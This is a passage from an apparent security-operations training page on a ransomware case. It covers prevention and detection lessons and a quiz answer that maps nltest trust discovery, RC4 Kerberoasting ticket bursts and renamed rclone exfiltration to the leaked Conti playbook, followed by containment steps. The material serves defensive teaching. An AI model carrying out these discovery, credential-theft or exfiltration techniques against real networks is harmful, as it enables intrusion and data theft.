    (1) **Prevention at the door:** the VPN account was unused but still enabled and had no MFA. Regular **access reviews** and **disabling leaver and unused accounts**, plus **MFA on all remote access**, would have removed or locked the door. Evidence: a report of enabled accounts with no logins for 90+ days, and remote-access accounts not in the MFA group. (2) **Detection at login:** a **dormant account suddenly logging in** to the VPN from an unusual country is a cheap, high-value alert — VPN gateway logs, NPS **6272** (access granted) events and the following **4624** logons on internal servers from the VPN-assigned IP (T1078, T1133). (3) **Detection during data theft:** about 100 GB of data left the network before encryption — firewall/proxy byte counts, Zeek `conn.log` with large `orig_bytes` to a new destination, or EDR showing an archiving or sync tool. Any of these, followed up quickly, could have stopped the attack before 7 May. A fourth point is response planning: knowing which IT systems the pipeline operation depended on could have shortened the precautionary shutdown.

### Question 3

On a Friday night you see, on one workstation in Finance: `nltest /domain_trusts`, then a burst of 4769 events with encryption type 0x17 for six service accounts, then a process whose original file name is `rclone.exe` running as `sync.exe`. What is the likely situation, which steps of the leaked Conti playbook do these match, and what do you do first?

??? success "Answer and explanation"
    This matches a **hands-on-keyboard ransomware intrusion** in progress, following the Conti-style playbook: `nltest /domain_trusts` is **domain trust discovery** (step 5, T1482); a burst of RC4 (`0x17`) service-ticket requests for many service accounts from one user is **Kerberoasting** (step 3, T1558.003); and **renamed rclone** is **exfiltration to cloud storage** (step 6, T1567.002). The attacker is past discovery and credential theft and is stealing data; staging and encryption (steps 7–8) may be hours away. First actions: escalate immediately as a high-severity incident; **isolate the workstation** (EDR network containment) and block the rclone destination at the proxy/firewall; disable or reset the user account and **reset the passwords of the targeted service accounts** (they may be cracked offline); check domain controllers and file servers for new services (7045), RMM installs and security tools being stopped; look for the same activity on other hosts. Do not wait for Monday — in the Conti workflow, encryption follows quickly once data is out.

## Related { #related }

- [Know Your Enemy — section overview](index.md)
- [Who attacks us and how](attacker-types.md) — attacker types, opportunistic vs targeted, and naming
- [Searching with Kibana and KQL](../siem-tools/kibana-kql.md) — the query language used in the hunts above
- [Signature and anomaly alerts](../events-alerts/signatures-anomalies-workflow.md) — fan-out scanning as an anomaly use case
- [Credential dumping and Mimikatz](../endpoint-attacks/credential-dumping-mimikatz.md) — LSASS and NTDS attacks in detail
- [Lateral movement, collection and exfiltration](../endpoint-attacks/lateral-collection-exfil.md) — the later steps of the playbook
- [Dwell time, intrusion type and attacker motivation](../intrusion-response/dwell-type-motivation.md) — why speed matters in ransomware cases
- [Kerberoasting](../../../adversary/kerberoasting.md) — the attack and its 4769 detection
- [LSASS dumping](../../../adversary/lsass-dumping.md) — T1003.001 in depth
- [SAM and NTDS extraction](../../../adversary/sam-ntds-extraction.md) — taking the domain's password hashes
- [Impair defenses and log clearing](../../../adversary/impair-defenses-log-clearing.md) — the "disable AV" step
